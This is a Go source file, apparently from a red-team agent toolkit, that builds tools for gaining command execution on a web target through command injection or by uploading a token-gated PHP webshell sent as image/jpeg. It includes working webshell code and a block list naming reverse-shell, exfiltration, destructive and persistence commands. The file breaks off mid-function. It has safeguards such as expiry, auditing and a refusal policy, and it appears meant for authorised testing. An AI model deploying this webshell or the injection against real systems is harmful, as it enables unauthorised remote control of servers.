package agent

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/artex/traffic"
	"github.com/Autumn-27/artex/wire"
	"github.com/Autumn-27/norma/permission"
	actool "github.com/Autumn-27/norma/tool"
)

// --- command policy ---

// redteamCommandCategories are the closed lists of refused commands. Every
// entry is matched case-insensitively after whitespace normalisation, before
// anything is sent. There is deliberately no allow_dangerous parameter.
var redteamCommandCategories = []struct {
	category string
	patterns []string
}{
	{"destructive", []string{
		"rm -rf /", "rm -rf /*", "rm -fr /", "mkfs", "dd if=", "dd of=/dev/",
		":(){:|:&};:", "shutdown", "reboot", "halt", "poweroff",
		"chmod -r 000 /", "chmod 000 /", "> /dev/sd", "truncate -s 0 /",
	}},
	{"persistence", []string{
		"crontab", "systemctl enable", "service ", "/etc/systemd",
		".ssh/authorized_keys", "useradd", "usermod", "passwd", "chpasswd",
		"schtasks", "reg add", "startup folder", "/etc/rc.local",
	}},
	{"outbound", []string{
		"curl", "wget", "nc ", "ncat", "netcat", "scp ", "ssh ", "socat",
		"bash -i", "/dev/tcp/", "nc -e", "telnet ", "rsync ", "dig @", "nslookup",
		"python -m http.server", "openssl s_client",
	}},
	{"mass_collection", []string{
		"find /", "tar -czf", "tar -cf", "/etc/shadow", "mysqldump", "pg_dump",
		"sqlite3 ", "zip -r /", "base64 /etc",
	}},
}

// redteamCommandRefusal reports the policy category a command hits, and a
// human-readable reason. An empty category means the command is allowed.
func redteamCommandRefusal(command string) (category, reason string) {
	norm := strings.ToLower(strings.Join(strings.Fields(command), " "))
	if norm == "" {
		return "empty", "the command is empty"
	}
	if len(command) > db.MaxRedteamCommandBytes {
		return "too_long", fmt.Sprintf("the command is longer than %d bytes", db.MaxRedteamCommandBytes)
	}
	for _, c := range redteamCommandCategories {
		for _, pattern := range c.patterns {
			if strings.Contains(norm, pattern) {
				return c.category, "the command matches the " + c.category + " policy (" + strings.TrimSpace(pattern) + ")"
			}
		}
	}
	return "", ""
}

// --- shared helpers ---

// redteamStore returns the session store and the task attribution.
func redteamStore(t *ToolSet, ctx context.Context) (*db.DB, string, error) {
	if t == nil || t.ts == nil {
		return nil, "", errors.New("this run has no exploration graph, so no GetShell session can be tracked")
	}
	handle := t.ts.DB()
	if handle == nil {
		return nil, "", errors.New("the database handle is not available for GetShell bookkeeping")
	}
	taskID := strings.TrimSpace(wireTaskID(ctx))
	if taskID == "" {
		return nil, "", errors.New("this tool needs a task run with a task id")
	}
	return handle, taskID, nil
}

// redteamSessionFor loads a session that belongs to this task's exploration.
func redteamSessionFor(ctx context.Context, t *ToolSet, sessionID int64) (*db.RedteamSession, *db.DB, error) {
	handle, _, err := redteamStore(t, ctx)
	if err != nil {
		return nil, nil, err
	}
	sess, err := handle.GetRedteamSession(ctx, sessionID)
	if err != nil {
		return nil, nil, fmt.Errorf("session %d cannot be read; use getshell_list to see the sessions of this task", sessionID)
	}
	if sess.ExplorationID != t.ts.ID() {
		return nil, nil, fmt.Errorf("session %d belongs to another task", sessionID)
	}
	return sess, handle, nil
}

func redteamSessionExpired(sess *db.RedteamSession, now time.Time) bool {
	return !sess.ExpiresAt.IsZero() && now.After(sess.ExpiresAt)
}

func redteamSessionURLWithQuery(rawURL string) (*url.URL, error) {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return nil, errors.New("the URL has to be an absolute http or https URL")
	}
	return u, nil
}

// --- getshell_open ---

type getshellUploadSpec struct {
	URL         string `json:"url"`
	Method      string `json:"method"`
	FileField   string `json:"file_field"`
	Filename    string `json:"filename"`
	ContentType string `json:"content_type"`
	Lang        string `json:"lang"`
}

type getshellOpenInput struct {
	Kind           string              `json:"kind"`
	SeedExchangeID string              `json:"seed_exchange_id"`
	Param          string              `json:"param"`
	In             string              `json:"in"`
	Template       string              `json:"template"`
	Shell          string              `json:"shell"`
	Upload         *getshellUploadSpec `json:"upload"`
	ShellURL       string              `json:"shell_url"`
	ShellParam     string              `json:"shell_param"`
	ExpiresInS     int                 `json:"expires_in_s"`
}

// getshellOpenOutput is the tool's answer.
type getshellOpenOutput struct {
	SessionID   int64    `json:"session_id,omitempty"`
	Kind        string   `json:"kind"`
	State       string   `json:"state"`
	Host        string   `json:"host"`
	URL         string   `json:"url"`
	Verified    bool     `json:"verified"`
	Verdict     string   `json:"verdict"`
	Reason      string   `json:"reason,omitempty"`
	ExpiresAt   string   `json:"expires_at,omitempty"`
	EvidenceIDs []string `json:"evidence_ids"`
	FootholdID  int64    `json:"foothold_fact_id,omitempty"`
	CapabilityID int64   `json:"capability_fact_id,omitempty"`
	Note        string   `json:"note,omitempty"`
}

func (t *ToolSet) getshellOpenTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellOpen,
		Description: "Open a target-bound GetShell session after proving, with a command marker, that a command really runs on the target. " +
			"kind=cmd_http uses a recorded request that already reaches a command injection: give seed_exchange_id, param, in and a template with exactly one {{CMD}} (for example \"127.0.0.1; {{CMD}}\"). " +
			"kind=webshell_http uploads one small PHP webshell through a recorded upload request and verifies it: give seed_exchange_id (the authenticated upload template), upload{url,method,file_field,filename,content_type,lang}, shell_url and shell_param. " +
			"A reflected input is reported as reflected_only and opens nothing; no foothold fact and no execute_command capability is written unless the marker verified twice. Sessions expire (default 30 minutes, max 2 hours) and count against 8 active sessions per task.",
		Schema: obj(map[string]any{
			"kind":             map[string]any{"type": "string", "enum": []any{db.RedteamKindCmdHTTP, db.RedteamKindWebshellHTTP}, "description": "cmd_http or webshell_http"},
			"seed_exchange_id": str("a complete exchange of this task that reaches the injection point (cmd_http) or carries the upload authentication (webshell_http)"),
			"param":            str("cmd_http: the parameter the command goes into"),
			"in":               map[string]any{"type": "string", "enum": []any{"query", "form", "json", "header", "path"}},
			"template":         str("cmd_http: the whole value with exactly one {{CMD}}"),
			"shell":            str("cmd_http: shell family, default sh"),
			"upload": map[string]any{
				"type": "object",
				"properties": map[string]any{
					"url":          str("absolute upload URL"),
					"method":       str("default POST"),
					"file_field":   str("the multipart field name, default file"),
					"filename":     str("the uploaded file name, default a random .php name"),
					"content_type": str("the part content type, default image/jpeg"),
					"lang":         map[string]any{"type": "string", "enum": []any{"php"}, "description": "only php in this build"},
				},
				"required": []any{"url"},
			},
			"shell_url":    str("webshell_http: the absolute URL the uploaded file is served from"),
			"shell_param":  str("webshell_http: the request parameter that carries the command, default cmd"),
			"expires_in_s": map[string]any{"type": "integer", "minimum": 60, "maximum": int(db.RedteamSessionTTLMax.Seconds())},
		}, "kind", "seed_exchange_id"),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in getshellOpenInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellOpen + " input: " + err.Error()), nil
			}
			out, err := runGetShellOpen(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolGetShellOpen + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolGetShellOpen + ": the result could not be encoded"), nil
			}
			if !out.Verified {
				return actool.Errorf(string(b)), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runGetShellOpen(ctx context.Context, t *ToolSet, in getshellOpenInput) (*getshellOpenOutput, error) {
	rec, err := redteamGate(ctx, toolGetShellOpen)
	if err != nil {
		return nil, err
	}
	ctx = WithWireRecorder(ctx, rec)
	reader, trafficTask, err := wafEvidenceReader(ctx, rec)
	if err != nil {
		return nil, err
	}
	handle, taskID, err := redteamStore(t, ctx)
	if err != nil {
		return nil, err
	}
	active, err := handle.CountActiveRedteamSessions(ctx, taskID)
	if err != nil {
		return nil, fmt.Errorf("the active session count could not be read: %w", err)
	}
	if active >= db.MaxActiveRedteamSessions {
		return nil, fmt.Errorf("this task already has %d active sessions: close one with %s before opening another", active, toolGetShellClose)
	}
	seed, err := redteamExchange(ctx, reader, trafficTask, in.SeedExchangeID)
	if err != nil {
		return nil, err
	}
	expires, err := redteamExpiry(in.ExpiresInS)
	if err != nil {
		return nil, err
	}
	switch strings.ToLower(strings.TrimSpace(in.Kind)) {
	case db.RedteamKindCmdHTTP:
		return openCmdHTTP(ctx, t, handle, reader, taskID, seed, in, expires)
	case db.RedteamKindWebshellHTTP:
		return openWebshellHTTP(ctx, t, handle, reader, taskID, seed, in, expires)
	}
	return nil, fmt.Errorf("unknown kind %q: use %s or %s", in.Kind, db.RedteamKindCmdHTTP, db.RedteamKindWebshellHTTP)
}

func redteamExpiry(seconds int) (time.Time, error) {
	ttl := db.RedteamSessionTTLDefault
	if seconds > 0 {
		ttl = time.Duration(seconds) * time.Second
	}
	if ttl < time.Minute {
		ttl = time.Minute
	}
	if ttl > db.RedteamSessionTTLMax {
		return time.Time{}, fmt.Errorf("expires_in_s is longer than the %s maximum", db.RedteamSessionTTLMax)
	}
	return time.Now().Add(ttl), nil
}

func openCmdHTTP(ctx context.Context, t *ToolSet, handle *db.DB, reader accessExchangeReader, taskID string,
	seed traffic.AccessExchange, in getshellOpenInput, expires time.Time) (*getshellOpenOutput, error) {
	param := strings.TrimSpace(in.Param)
	if param == "" {
		return nil, errors.New("param is required for cmd_http")
	}
	if strings.Count(in.Template, "{{CMD}}") != 1 {
		return nil, errors.New("template has to contain exactly one {{CMD}} for cmd_http")
	}
	place := strings.TrimSpace(in.In)
	if place == "" {
		place = traffic.ProbeInQuery
	}
	if found, _, ferr := traffic.FindProbeValue(seed, in.In, param); ferr == nil {
		place = found
	}
	sender := newRedteamSender(ctx, toolGetShellOpen, seed)
	seedReq, err := sender.request(seed)
	if err != nil {
		return nil, err
	}
	// The target gate and the egress policy are checked before any request.
	if err := validateWireRequests(ctx, toolGetShellOpen, []wire.RawHTTPRequest{seedReq}); err != nil {
		return nil, err
	}
	out := &getshellOpenOutput{Kind: db.RedteamKindCmdHTTP, State: "none", EvidenceIDs: []string{}}
	verdict := runCommandMarker(
		func(outNonce, inNonce string) (string, error) {
			return strings.Replace(in.Template, "{{CMD}}", MarkerShellCommand(outNonce, inNonce), 1), nil
		},
		func(_ int, rendered string) (traffic.AccessAnswer, string, error) {
			req, rerr := sender.withValue(place, param, rendered)
			if rerr != nil {
				return traffic.AccessAnswer{}, "", rerr
			}
			answer, shown, derr := sender.deliver(req, true)
			if shown.ExchangeID != "" {
				out.EvidenceIDs = append(out.EvidenceIDs, shown.ExchangeID)
			}
			return answer, shown.ExchangeID, derr
		})
	out.Verdict, out.Reason = verdict.Verdict, verdict.Reason
	out.EvidenceIDs = append(out.EvidenceIDs, verdict.ExchangeIDs...)
	host := redteamHostOf(seed.URL)
	out.Host, out.URL = host, seed.URL
	if !verdict.Confirmed {
		return out, nil
	}
	sess := db.RedteamSession{
		TaskID: taskID, ExplorationID: t.ts.ID(), IntentID: redteamIntent(ctx),
		Kind: db.RedteamKindCmdHTTP, State: db.RedteamStateActive,
		Host: host, URL: seed.URL, Method: seed.Method, Param: param, Location: place,
		RenderTemplate: in.Template,
		SeedExchangeID: seed.ID, AuthExchangeID: seed.ID,
		MarkerHash: redteamHashHex([]byte(MarkerExpectedToken("marker"))),
		ExpiresAt:  expires, EvidenceIDs: out.EvidenceIDs,
		Cleanup: []byte(`{"kind":"cmd_http","artifacts":[]}`),
	}
	now := time.Now()
	sess.VerifiedAt = &now
	sess.LastUsedAt = &now
	id, err := handle.CreateRedteamSession(ctx, sess)
	if err != nil {
		return nil, fmt.Errorf("the session could not be recorded: %w", err)
	}
	out.SessionID, out.State, out.Verified = id, db.RedteamStateActive, true
	out.ExpiresAt = redteamNowRFC3339(expires)
	if err := getshellRecordVerified(ctx, t, handle, id, &sess, out); err != nil {
		out.Note = err.Error()
	}
	return out, nil
}

func openWebshellHTTP(ctx context.Context, t *ToolSet, handle *db.DB, reader accessExchangeReader, taskID string,
	seed traffic.AccessExchange, in getshellOpenInput, expires time.Time) (*getshellOpenOutput, error) {
	if in.Upload == nil || strings.TrimSpace(in.Upload.URL) == "" {
		return nil, errors.New("upload.url is required for webshell_http")
	}
	lang := strings.ToLower(strings.TrimSpace(in.Upload.Lang))
	if lang == "" {
		lang = "php"
	}
	if lang != "php" {
		return nil, fmt.Errorf("webshell_http supports lang=php in this build, got %q", lang)
	}
	shellURL, err := redteamSessionURLWithQuery(in.ShellURL)
	if err != nil {
		return nil, fmt.Errorf("shell_url: %w", err)
	}
	param := strings.TrimSpace(in.ShellParam)
	if param == "" {
		param = "cmd"
	}
	if !regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]{0,30}$`).MatchString(param) {
		return nil, errors.New("shell_param has to be a simple parameter name")
	}
	filename := strings.TrimSpace(in.Upload.Filename)
	if filename == "" {
		nonce, nerr := markerNonce()
		if nerr != nil {
			return nil, nerr
		}
		filename = nonce[:10] + ".php"
	}
	if !strings.HasSuffix(strings.ToLower(filename), ".php") {
		return nil, errors.New("filename has to end in .php for a PHP webshell")
	}
	if strings.ContainsAny(filename, "/\\") {
		return nil, errors.New("filename must not contain a path separator")
	}
	contentType := strings.TrimSpace(in.Upload.ContentType)
	if contentType == "" {
		contentType = "image/jpeg"
	}
	fileField := strings.TrimSpace(in.Upload.FileField)
	if fileField == "" {
		fileField = "file"
	}
	method := strings.ToUpper(strings.TrimSpace(in.Upload.Method))
	if method == "" {
		method = http.MethodPost
	}
	headerName, token, shell, err := redteamPHPShell(param, filename)
	if err != nil {
		return nil, err
	}
	body, contentTypeHeader, err := redteamMultipartBody(fileField, filename, contentType, shell)
	if err != nil {
		return nil, err
	}
	out := &getshellOpenOutput{Kind: db.RedteamKindWebshellHTTP, State: "none", EvidenceIDs: []string{}}
	out.Host, out.URL = redteamHostOf(seed.URL), shellURL.String()

	upload := seed
	upload.Method = method
	upload.URL = strings.TrimSpace(in.Upload.URL)
	upload.Body = body
	upload.Headers = redteamReplaceHeader(upload.Headers, "Content-Type", contentTypeHeader)
	sender := newRedteamSender(ctx, toolGetShellOpen, upload)
	req, err := sender.request(upload)
	if err != nil {
		return nil, err
	}
	verifierCheck := seed
	verifierCheck.Method = http.MethodGet
	verifierCheck.URL = shellURL.String()
	verifierCheck.Body = nil
	verifierReq, err := newRedteamSender(ctx, toolGetShellOpen, verifierCheck).request(verifierCheck)
	if err != nil {
		return nil, err
	}
	if err := validateWireRequests(ctx, toolGetShellOpen, []wire.RawHTTPRequest{req, verifierReq}); err != nil {
		return nil, err
	}
	_, shown, derr := sender.deliver(req, true)
	if shown.ExchangeID != "" {
		out.EvidenceIDs = append(out.EvidenceIDs, shown.ExchangeID)
	}
	if derr != nil {
		out.Verdict, out.Reason = MarkerNotSent, "the upload request was not completed: "+derr.Error()
		return out, nil
	}
	if shown.Status < 200 || shown.Status > 399 {
		out.Verdict, out.Reason = "upload_rejected", fmt.Sprintf("the upload answered status %d", shown.Status)
		return out, nil
	}

	// Verify the webshell with the same marker oracle.
	verify := seed
	verify.Method = http.MethodGet
	verify.URL = shellURL.String()
	verify.Body = nil
	verify.Headers = redteamDropFraming(redteamReplaceHeader(seed.Headers, headerName, token))
	verifier := newRedteamSender(ctx, toolGetShellOpen, verify)
	verdict := runCommandMarker(
		func(outNonce, inNonce string) (string, error) {
			return MarkerShellCommand(outNonce, inNonce), nil
		},
		func(_ int, rendered string) (traffic.AccessAnswer, string, error) {
			x, werr := traffic.WithProbeValue(verify, traffic.ProbeInQuery, param, rendered)
			if werr != nil {
				return traffic.AccessAnswer{}, "", werr
			}
			vreq, rerr := verifier.request(x)
			if rerr != nil {
				return traffic.AccessAnswer{}, "", rerr
			}
			answer, vshown, serr := verifier.deliver(vreq, true)
			if vshown.ExchangeID != "" {
				out.EvidenceIDs = append(out.EvidenceIDs, vshown.ExchangeID)
			}
			return answer, vshown.ExchangeID, serr
		})
	out.Verdict, out.Reason = verdict.Verdict, verdict.Reason
	out.EvidenceIDs = append(out.EvidenceIDs, verdict.ExchangeIDs...)
	if !verdict.Confirmed {
		out.Reason = strings.TrimSpace(out.Reason + " (the uploaded file is left in place only if the upload landed; no session was opened)")
		return out, nil
	}
	authExchange := ""
	if len(verdict.ExchangeIDs) > 0 {
		authExchange = verdict.ExchangeIDs[0]
	}
	cleanup, _ := json.Marshal(map[string]any{
		"kind": "webshell_http", "filename": filename, "shell_url": shellURL.String(),
		"param": param, "auth_exchange_id": authExchange, "marker": "__artex_cleanup__",
	})
	sess := db.RedteamSession{
		TaskID: taskID, ExplorationID: t.ts.ID(), IntentID: redteamIntent(ctx),
		Kind: db.RedteamKindWebshellHTTP, State: db.RedteamStateActive,
		Host: redteamHostOf(shellURL.String()), URL: shellURL.String(), Method: http.MethodGet,
		Param: param, Location: traffic.ProbeInQuery,
		SeedExchangeID: seed.ID, AuthExchangeID: authExchange,
		MarkerHash: redteamHashHex([]byte(MarkerExpectedToken("marker"))),
		ExpiresAt:  expires, EvidenceIDs: out.EvidenceIDs, Cleanup: cleanup,
	}
	now := time.Now()
	sess.VerifiedAt = &now
	sess.LastUsedAt = &now
	id, err := handle.CreateRedteamSession(ctx, sess)
	if err != nil {
		return nil, fmt.Errorf("the session could not be recorded: %w", err)
	}
	out.SessionID, out.State, out.Verified = id, db.RedteamStateActive, true
	out.ExpiresAt = redteamNowRFC3339(expires)
	if err := getshellRecordVerified(ctx, t, handle, id, &sess, out); err != nil {
		out.Note = err.Error()
	}
	return out, nil
}

// getshellRecordVerified writes the foothold fact, the execute_command
// capability and the open action, and links the session to the capability node.
func getshellRecordVerified(ctx context.Context, t *ToolSet, handle *db.DB, sessionID int64, sess *db.RedteamSession, out *getshellOpenOutput) error {
	footholdPayload := map[string]any{
		"subtype":      db.FactSubtypeFoothold,
		"session_id":   sessionID,
		"kind":         sess.Kind,
		"state":        db.RedteamStateActive,
		"host":         sess.Host,
		"url":          sess.URL,
		"verified":     true,
		"verified_at":  redteamNowRFC3339(*sess.VerifiedAt),
		"expires_at":   redteamNowRFC3339(sess.ExpiresAt),
		"marker_hash":  sess.MarkerHash,
		"evidence_ids": out.EvidenceIDs,
	}
	intent := redteamIntent(ctx)
	footholdID, err := t.ts.AddNode(db.KindFact, footholdPayload, 0, "confirmed", t.worker, nil)
	if err != nil {
		return fmt.Errorf("the session is open but the foothold fact could not be recorded: %w", err)
	}
	out.FootholdID = footholdID
	if intent > 0 {
		_ = t.ts.Link(intent, db.RelYields, footholdID)
	}
	capPayload := map[string]any{
		"subtype":      db.FactSubtypeCapability,
		"status":       "held",
		"holder":       fmt.Sprintf("foothold:%d", sessionID),
		"verb":         "execute_command",
		"object":       sess.Host,
		"evidence":     fmt.Sprintf("verified command execution through %s on %s (session %d)", sess.Kind, sess.Host, sessionID),
		"confidence":   "observed",
		"verified":     true,
		"proving_ids":  []int64{footholdID},
		"traffic_refs": out.EvidenceIDs,
	}
	capID, cerr := t.ts.AddNode(db.KindFact, capPayload, 0, "confirmed", t.worker, nil)
	if cerr != nil {
		return fmt.Errorf("the session is open but the execute_command capability could not be recorded: %w", cerr)
	}
	out.CapabilityID = capID
	if err := handle.SetRedteamSessionCapability(ctx, sessionID, capID); err != nil {
		return fmt.Errorf("the session is open but the capability link could not be stored: %w", err)
	}
	_ = t.ts.Link(footholdID, db.RelDerivedFrom, capID)
	if intent > 0 {
		_ = t.ts.Link(intent, db.RelYields, capID)
	}
	if _, err := handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
		SessionID: sessionID, TaskID: sess.TaskID, IntentID: intent,
		Action: db.RedteamActionOpen, Status: "verified", ExchangeIDs: out.EvidenceIDs,
	}); err != nil {
		return fmt.Errorf("the session is open but the audit row could not be written: %w", err)
	}
	return nil
}

// redteamPHPShell builds a minimal, token-gated PHP webshell.
func redteamPHPShell(param, filename string) (headerName, token, shell string, err error) {
	nonce, err := markerNonce()
	if err != nil {
		return "", "", "", err
	}
	token = nonce
	headerName = "X-Artex-" + nonce[:8]
	shell = "<?php\n" +
		"$t='" + token + "';\n" +
		"$h='" + strings.ToUpper(strings.ReplaceAll(headerName, "-", "_")) + "';\n" +
		"if((isset($_SERVER['HTTP_'.$h])?$_SERVER['HTTP_'.$h]:'')!==$t){http_response_code(404);exit;}\n" +
		"$p='" + param + "';\n" +
		"if(isset($_REQUEST[$p])){\n" +
		"  if($_REQUEST[$p]==='__artex_cleanup__'){@unlink(__FILE__);echo 'ARTEX-REMOVED';exit;}\n" +
		"  system($_REQUEST[$p]);\n" +
		"}\n"
	_ = filename
	return headerName, token, shell, nil
}

// redteamMultipartBody builds the upload body and its Content-Type header.
func redteamMultipartBody(field, filename, contentType, content string) ([]byte, string, error) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	part, err := w.CreatePart(map[string][]string{
		"Content-Disposition": {fmt.Sprintf(`form-data; name=%q; filename=%q`, field, filename)},
		"Content-Type":        {contentType},
	})
	if err != nil {
		return nil, "", err
	}
	if _, err := part.Write([]byte(content)); err != nil {
		return nil, "", err
	}
	if err := w.Close(); err != nil {
		return nil, "", err
	}
	return buf.Bytes(), w.FormDataContentType(), nil
}

func redteamReplaceHeader(in []traffic.HARHeader, name, value string) []traffic.HARHeader {
	out := make([]traffic.HARHeader, 0, len(in)+1)
	replaced := false
	for _, h := range in {
		if strings.EqualFold(strings.TrimSpace(h.Name), name) {
			if !replaced {
				out = append(out, traffic.HARHeader{Name: name, Value: value})
				replaced = true
			}
			continue
		}
		out = append(out, h)
	}
	if !replaced {
		out = append(out, traffic.HARHeader{Name: name, Value: value})
	}
	return out
}

func redteamDropFraming(in []traffic.HARHeader) []traffic.HARHeader {
	out := make([]traffic.HARHeader, 0, len(in))
	for _, h := range in {
		switch strings.ToLower(strings.TrimSpace(h.Name)) {
		case "content-length", "transfer-encoding":
			continue
		}
		out = append(out, h)
	}
	return out
}

func redteamHostOf(rawURL string) string {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return ""
	}
	return u.Hostname()
}

// --- getshell_exec ---

type getshellExecInput struct {
	SessionID      int64  `json:"session_id"`
	Command        string `json:"command"`
	TimeoutS       int    `json:"timeout_s"`
	MaxOutputBytes int    `json:"max_output_bytes"`
}

type getshellExecOutput struct {
	SessionID   int64    `json:"session_id"`
	Status      string   `json:"status"`
	Output      string   `json:"output,omitempty"`
	OutputBytes int      `json:"output_bytes"`
	Truncated   bool     `json:"truncated,omitempty"`
	ExchangeIDs []string `json:"exchange_ids"`
	Reason      string   `json:"reason,omitempty"`
}

func (t *ToolSet) getshellExecTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellExec,
		Description: "Run one bounded command on an opened GetShell session and return its output. The command is checked against a policy before anything is sent: destructive, persistence, privilege-escalation, mass-collection and outbound commands are refused (use ask_operator instead). " +
			"Limits: 1024 bytes of command, 30 seconds, 64 KiB of output, 100 executions per session. Every execution is recorded as task evidence and audited as a digest. A session whose seed or authentication exchange is gone is marked stale and is not replayed.",
		Schema: obj(map[string]any{
			"session_id":       map[string]any{"type": "integer", "description": "id from getshell_open or getshell_list"},
			"command":          str("the shell command, at most 1024 bytes; prefer id, whoami, hostname, uname -a, pwd, ls, ps"),
			"timeout_s":        map[string]any{"type": "integer", "minimum": 1, "maximum": int(db.RedteamExecTimeout.Seconds())},
			"max_output_bytes": map[string]any{"type": "integer", "minimum": 1, "maximum": db.MaxRedteamOutputBytes},
		}, "session_id", "command"),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in getshellExecInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellExec + " input: " + err.Error()), nil
			}
			out, err := runGetShellExec(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolGetShellExec + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolGetShellExec + ": the result could not be encoded"), nil
			}
			if out.Status != "ok" {
				return actool.Errorf(string(b)), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runGetShellExec(ctx context.Context, t *ToolSet, in getshellExecInput) (*getshellExecOutput, error) {
	rec, err := redteamGate(ctx, toolGetShellExec)
	if err != nil {
		return nil, err
	}
	ctx = WithWireRecorder(ctx, rec)
	reader, trafficTask, err := wafEvidenceReader(ctx, rec)
	if err != nil {
		return nil, err
	}
	sess, handle, err := redteamSessionFor(ctx, t, in.SessionID)
	if err != nil {
		return nil, err
	}
	out := &getshellExecOutput{SessionID: in.SessionID, ExchangeIDs: []string{}}
	now := time.Now()
	if sess.State != db.RedteamStateActive {
		out.Status, out.Reason = "refused", "the session is "+sess.State+", not active"
		return out, nil
	}
	if redteamSessionExpired(sess, now) {
		_ = handle.SetRedteamSessionState(ctx, sess.ID, db.RedteamStateStale, nil)
		out.Status, out.Reason = "refused", "the session expired; it was marked stale. Open a new one"
		return out, nil
	}
	if category, reason := redteamCommandRefusal(in.Command); category != "" {
		// Audited as a refusal, with no request sent.
		_, _ = handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
			SessionID: sess.ID, TaskID: sess.TaskID, IntentID: redteamIntent(ctx),
			Action: db.RedteamActionExec, CommandSHA256: redteamHashHex([]byte(in.Command)),
			CommandLen: len(in.Command), Status: "refused:" + category,
		})
		out.Status, out.Reason = "refused", reason+"; use ask_operator for this"
		return out, nil
	}
	execCount, err := handle.CountRedteamSessionActions(ctx, sess.ID, db.RedteamActionExec)
	if err != nil {
		return nil, fmt.Errorf("the execution count could not be read: %w", err)
	}
	if execCount >= db.MaxRedteamExecPerSession {
		out.Status, out.Reason = "refused", fmt.Sprintf("this session reached the %d-execution limit; close it and open a new one", db.MaxRedteamExecPerSession)
		return out, nil
	}
	limit := in.MaxOutputBytes
	if limit <= 0 || limit > db.MaxRedteamOutputBytes {
		limit = db.MaxRedteamOutputBytes
	}
	timeout := db.RedteamExecTimeout
	if in.TimeoutS > 0 && time.Duration(in.TimeoutS)*time.Second < timeout {
		timeout = time.Duration(in.TimeoutS) * time.Second
	}
	execCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	// A fresh read of the seed exchange keeps a deleted or expired session from
	// being replayed: the authentication is never cached.
	seed, err := redteamExchange(execCtx, reader, trafficTask, sess.SeedExchangeID)
	if err != nil {
		_ = handle.SetRedteamSessionState(execCtx, sess.ID, db.RedteamStateStale, nil)
		out.Status, out.Reason = "stale", "the seed exchange is gone; the session was marked stale"
		return out, nil
	}
	req, err := getshellExecRequest(execCtx, reader, trafficTask, sess, seed, in.Command)
	if err != nil {
		out.Status, out.Reason = "refused", err.Error()
		return out, nil
	}
	sender := newRedteamSender(execCtx, toolGetShellExec, req.base)
	wireReq, err := sender.request(req.request)
	if err != nil {
		out.Status, out.Reason = "refused", err.Error()
		return out, nil
	}
	answer, shown, derr := sender.deliver(wireReq, true)
	if shown.ExchangeID != "" {
		out.ExchangeIDs = append(out.ExchangeIDs, shown.ExchangeID)
	}
	if derr != nil {
		_ = handle.SetRedteamSessionState(ctx, sess.ID, db.RedteamStateStale, nil)
		out.Status, out.Reason = "stale", "the session did not answer ("+derr.Error()+"); it was marked stale"
		_, _ = handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
			SessionID: sess.ID, TaskID: sess.TaskID, IntentID: redteamIntent(ctx),
			Action: db.RedteamActionExec, CommandSHA256: redteamHashHex([]byte(in.Command)),
			CommandLen: len(in.Command), Status: "stale", ExchangeIDs: out.ExchangeIDs,
		})
		return out, nil
	}
	output := answer.Body
	truncated := false
	if len(output) > limit {
		output = output[:limit]
		truncated = true
	}
	out.Status = "ok"
	out.Output = string(output)
	out.OutputBytes = len(output)
	out.Truncated = truncated
	if len(strings.TrimSpace(out.Output)) == 0 {
		out.Status = "no_output"
		out.Reason = "the command returned no visible output; it may have run without printing anything"
	}
	renewed := now.Add(db.RedteamSessionTTLDefault)
	if renewed.After(sess.ExpiresAt) {
		renewed = sess.ExpiresAt
	}
	_ = handle.TouchRedteamSession(ctx, sess.ID, now, renewed)
	_ = handle.AppendRedteamSessionEvidence(ctx, sess.ID, out.ExchangeIDs)
	_, _ = handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
		SessionID: sess.ID, TaskID: sess.TaskID, IntentID: redteamIntent(ctx),
		Action: db.RedteamActionExec, CommandSHA256: redteamHashHex([]byte(in.Command)),
		CommandLen: len(in.Command), OutputSHA256: redteamHashHex([]byte(out.Output)),
		OutputLen: out.OutputBytes, Status: out.Status, ExchangeIDs: out.ExchangeIDs,
	})
	return out, nil
}

// getshellExecResult is the request an exec will send plus the exchange whose
// headers it reuses.
type getshellExecResult struct {
	base    traffic.AccessExchange
	request traffic.AccessExchange
}

// getshellExecRequest renders the exec request for a session. A webshell session
// re-reads its authentication headers (including the per-shell token) from the
// recorded marker exchange, which is why no token is stored in the session row.
func getshellExecRequest(ctx context.Context, reader accessExchangeReader, trafficTask int64, sess *db.RedteamSession,
	seed traffic.AccessExchange, command string) (getshellExecResult, error) {
	switch sess.Kind {
	case db.RedteamKindCmdHTTP:
		// The command is rendered into the injection context the session was
		// opened with ("127.0.0.1; {{CMD}}"), not substituted as a bare value:
		// otherwise the application would never reach a command.
		value := command
		if strings.TrimSpace(sess.RenderTemplate) != "" {
			if strings.Count(sess.RenderTemplate, "{{CMD}}") != 1 {
